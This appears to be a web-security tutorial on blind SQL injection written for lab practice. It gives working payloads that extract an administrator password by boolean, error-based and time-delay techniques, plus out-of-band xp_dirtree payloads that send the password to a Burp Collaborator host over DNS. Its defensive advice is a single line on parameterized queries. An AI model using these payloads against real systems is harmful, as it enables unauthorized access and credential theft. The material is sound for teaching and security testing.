# SQL Injection - Blind SQL Injection

## Quick Links

**Jump to a section on this page:**

- [1. Exploiting Blind SQL Injection by Triggering Conditional Responses](#1-exploiting-blind-sql-injection-by-triggering-conditional-responses)
  - [1.1. Basic Technique](#11-basic-technique)
  - [1.2. Extracting Data](#12-extracting-data)
  - [1.3. Example](#13-example)
    - [1.3.1. Find the Boolean Signal](#131-find-the-boolean-signal)
    - [1.3.2. Confirm Database Information](#132-confirm-database-information)
    - [1.3.3. Find the Password Length](#133-find-the-password-length)
    - [1.3.4. Extract the Password Character-by-Character](#134-extract-the-password-character-by-character)
  - [1.4. The Entire Attack](#14-the-entire-attack)
- [2. Error-Based SQL Injection](#2-error-based-sql-injection)
- [3. Blind SQLi via Conditional Errors](#3-blind-sqli-via-conditional-errors)
  - [3.1. Then Extract Information](#31-then-extract-information)
- [4. Verbose SQL Error Messages](#4-verbose-sql-error-messages)
  - [4.1. Error Messages Can Reveal the SQL Query](#41-error-messages-can-reveal-the-sql-query)
  - [4.2. Errors Can Sometimes Reveal Actual Data](#42-errors-can-sometimes-reveal-actual-data)
  - [4.3. The Key Idea](#43-the-key-idea)
- [5. Blind SQLi via Time Delays](#5-blind-sqli-via-time-delays)
  - [5.1. The Idea](#51-the-idea)
  - [5.2. Extracting Data](#52-extracting-data)
- [6. Out-of-Band (OAST) SQL Injection](#6-out-of-band-oast-sql-injection)
  - [6.1. Why OAST Is Powerful](#61-why-oast-is-powerful)
  - [6.2. Big Picture](#62-big-picture)
- [7. How to Prevent Blind SQL Injection Attacks?](#7-how-to-prevent-blind-sql-injection-attacks)

**Related:** [SQL Injection](../README.md)

---

Blind SQL injection occurs when an application is vulnerable to SQL injection, but its **HTTP responses do not contain** the results of the **relevant SQL query** or the details of any database errors.

## 1. Exploiting Blind SQL Injection by Triggering Conditional Responses

The application uses a `TrackingId` cookie in a SQL query:
    
```sql
SELECT TrackingId FROM TrackedUsers
WHERE TrackingId = '...'
```
    
Although query results aren't shown, the application reveals whether the query returned a row through a **"Welcome back"** message.
    
This creates a **boolean oracle**: you can inject a condition and observe whether it is **true or false**.
    

### 1.1. Basic Technique

```text
xyz' AND '1'='1
```

-> Condition is **true** -> "Welcome back"

```text
xyz' AND '1'='2
```

-> Condition is **false** -> no "Welcome back"

Therefore, you can ask the database **yes/no questions** and infer information.

### 1.2. Extracting Data

For example, to determine an Administrator's password:

```sql
xyz' AND SUBSTRING(
    (SELECT Password FROM Users WHERE Username = 'Administrator'),
    1, 1
) > 'm
```

- If "Welcome back" appears -> first character is greater than `m`.
    
- If it doesn't -> it isn't greater than `m`.
    
- Narrow the possibilities until you determine the exact character.
    

Then move to character 2, 3, 4, etc., until the entire password is recovered.

**Core idea:**

> **Blind SQL injection = inject a condition -> observe true/false behavior -> use those observations to extract data one character at a time.**

The important concept isn't the `"Welcome back"` message itself; it's the **difference in application behavior that acts as a signal from the database**.

### 1.3. Example

**Goal:** Extract the administrator's password even though the application never directly shows database results.

#### 1.3.1. Find the Boolean Signal

Modify the `TrackingId` cookie:
```text
xyz' AND '1'='1
```
-> **"Welcome back" appears** -> TRUE
```text
xyz' AND '1'='2
```
-> **"Welcome back" disappears** -> FALSE

So the application's response becomes a **yes/no signal from the database**.

#### 1.3.2. Confirm Database Information

Ask the database questions:
- Does the *users table* exist?
```sql
TrackingId=xyz' AND (SELECT 'a' FROM users LIMIT 1)='a
```
- Does an *administrator user* exist?
```sql
TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator')='a
```
You do this by injecting SQL conditions and checking whether **"Welcome back"** appears.

#### 1.3.3. Find the Password Length

Ask: Is password length > 1? 
Gradually increase the length until there's an answer.
```sql
TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>1)='a

TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>2)='a
```
When the answer changes from **TRUE -> FALSE**, you've found the length.

#### 1.3.4. Extract the Password Character-by-Character

Use:
```sql
TrackingId=xyz' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a
```
to ask:

> "Is the first character `a`?"

Then:
```text
a, b, c, ... z, 0, 1, ... 9
```
Burp **Intruder** automates these many requests.
If one response contains **"Welcome back"**, you've found the character.
Then repeat for position 1 -> n:
```sql
TrackingId=xyz' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='§a§
```
---

### 1.4. The Entire Attack

```text
Inject SQL
    v
Ask a TRUE/FALSE question
    v
Look at application response
    v
TRUE/FALSE tells you something about the database
    v
Repeat many times
    v
Recover password
```
---
## 2. Error-Based SQL Injection

Error-based SQL injection refers to cases where you're able to use **error messages** to either extract or infer sensitive data from the database, even in blind contexts. The possibilities depend on the configuration of the database and the types of errors you're able to trigger:

- You may be able to induce the application to **return a specific error response** based on the result of a *boolean expression*. You can exploit this in the same way as the [conditional responses](https://portswigger.net/web-security/sql-injection/blind#exploiting-blind-sql-injection-by-triggering-conditional-responses) we looked at in the previous section. For more information, see [Exploiting blind SQL injection by triggering conditional errors](https://portswigger.net/web-security/sql-injection/blind#exploiting-blind-sql-injection-by-triggering-conditional-errors).
- You may be able to trigger error messages that output the data returned by the query. This effectively turns otherwise blind SQL injection vulnerabilities into visible ones. For more information, see [Extracting sensitive data via verbose SQL error messages](https://portswigger.net/web-security/sql-injection/blind#extracting-sensitive-data-via-verbose-sql-error-messages).

---
## 3. Blind SQLi via Conditional Errors

This is basically the **same idea as the previous blind SQL injection**, but instead of using `"Welcome back"` as the signal, you use a **database error**.

If the application doesn't behave differently when a query returns data, you can deliberately make the database **crash/error when a condition is TRUE**.

For example:
```sql
CASE WHEN (1=1) THEN 1/0 ELSE 'a' END
```

- `1=1` -> TRUE -> executes `1/0` -> **database error**
- `1=2` -> FALSE -> returns `'a'` -> **no error**
    

If the application's HTTP response is different when an error occurs, you now have your **TRUE/FALSE signal**.

### 3.1. Then Extract Information

You can ask questions like:

> "Is the first character of Administrator's password greater than `m`?"

Conceptually:
```text
IF condition is TRUE
    -> cause database error
ELSE
    -> don't cause error
```
Then observe:
```text
Error response -> TRUE
Normal response -> FALSE
```
Repeat this character-by-character to extract the information.
```sql
xyz' AND (SELECT CASE WHEN (Username = 'Administrator' AND SUBSTRING(Password, 1, 1) > 'm') THEN 1/0 ELSE 'a' END FROM Users)='a
```

---
## 4. Verbose SQL Error Messages

This technique exploits **detailed database error messages** that accidentally reveal information to the attacker.

### 4.1. Error Messages Can Reveal the SQL Query

For example, entering a `'` might produce:
```sql
Unterminated string literal...
SELECT * FROM tracking WHERE id = '''
```

This tells the attacker:

- The application is using SQL.
- Their input is being inserted into the query.
- The input is inside a **quoted string**.
- They can potentially manipulate the query structure.
    
---

### 4.2. Errors Can Sometimes Reveal Actual Data

Normally, blind SQLi means:

```text
Database -> Application -> "something happened"
```

You don't see the actual database value.
But if the application includes database errors in its response, you can potentially make the database **put the data inside the error message**.

For example:
```sql
CAST((SELECT example_column FROM example_table) AS int)
```
If `example_column` contains:
```text
Example data
```
but you're forcing it to become an integer, the database may respond with something like:
```text
ERROR: invalid input syntax for type integer: "Example data"
```
Now the supposedly hidden data is directly visible in the error.

### 4.3. The Key Idea

**Normal blind SQLi:**
Ask question -> observe behavior -> infer answer

**Verbose error SQLi:**
Cause error -> database includes data in error -> read data directly

---
## 5. Blind SQLi via Time Delays

This is another way to get a **TRUE/FALSE signal** when the application doesn't show useful responses or errors.

### 5.1. The Idea

Instead of:
- TRUE -> "Welcome back"
- TRUE -> database error

you use:

- **TRUE -> deliberately make the database wait**    
- **FALSE -> respond normally**
    

For example, on Microsoft SQL Server:
```sql
IF (1=1) WAITFOR DELAY '0:0:10'
```
-> Condition is **TRUE** -> response takes ~10 seconds.

```sql
IF (1=2) WAITFOR DELAY '0:0:10'
```
-> Condition is **FALSE** -> response arrives normally.

So:
```text
Fast response  -> FALSE
Slow response  -> TRUE
```
### 5.2. Extracting Data

You can then ask questions such as:

> "Is the first character of the Administrator password greater than `m`?"

Conceptually:

```text
IF condition is TRUE
    -> wait 10 seconds
ELSE
    -> respond immediately
```

Repeat this for different characters and positions to reconstruct the data.

```sql
'; IF (SELECT COUNT(Username) FROM Users WHERE Username = 'Administrator' AND SUBSTRING(Password, 1, 1) > 'm') = 1 WAITFOR DELAY '0:0:{delay}'--
```

---
## 6. Out-of-Band (OAST) SQL Injection

OAST is useful when the application *doesn't reveal anything* through its normal HTTP response.

The attacker makes the database perform a **network request to a server they control**.

```text
SQL injection
      v
Database performs DNS request
      v
Burp Collaborator receives it
      v
Attacker detects the interaction
```

DNS is commonly used because many networks allow DNS traffic.

### 6.1. Why OAST Is Powerful

The attacker can potentially put extracted data **inside the DNS request**:

```text
Database
   v
Extract data
   v
Include data in DNS request
   v
Burp Collaborator
   v
Attacker receives the data
```
```sql
'; exec master..xp_dirtree '//0efdymgw1o5w9inae8mg4dfrgim9ay.burpcollaborator.net/a'--
```
So instead of relying on the application's HTTP response, the attacker uses an **external network channel** to communicate with the database.

```sql
'; declare @p varchar(1024);set @p=(SELECT password FROM users WHERE username='Administrator');exec('master..xp_dirtree "//'+@p+'.cwcsgt05ikji0n1f2qlzn5118sek29.burpcollaborator.net/a"')--
```
This triggers a DNS lookup, allowing you to view the captured password:
```text
S3cure.cwcsgt05ikji0n1f2qlzn5118sek29.burpcollaborator.net
```
### 6.2. Big Picture

```text
             Hidden database information
                       v
                 SQL injection
                       v
        +--------------+--------------+
        v                             v
 Conditional behavior               OAST
        v                             v
 Application response          External network request
        v                             v
     Infer data                 Detect/exfiltrate data
```

**Core idea:** Blind SQL injection doesn't necessarily require seeing the database output. An attacker can exploit **observable side channels** - including external network interactions - to obtain information.

---
## 7. How to Prevent Blind SQL Injection Attacks?

As with regular SQL injection, blind SQL injection attacks can be prevented through the careful use of **parameterized queries**, which ensure that user input cannot interfere with the structure of the intended SQL query.
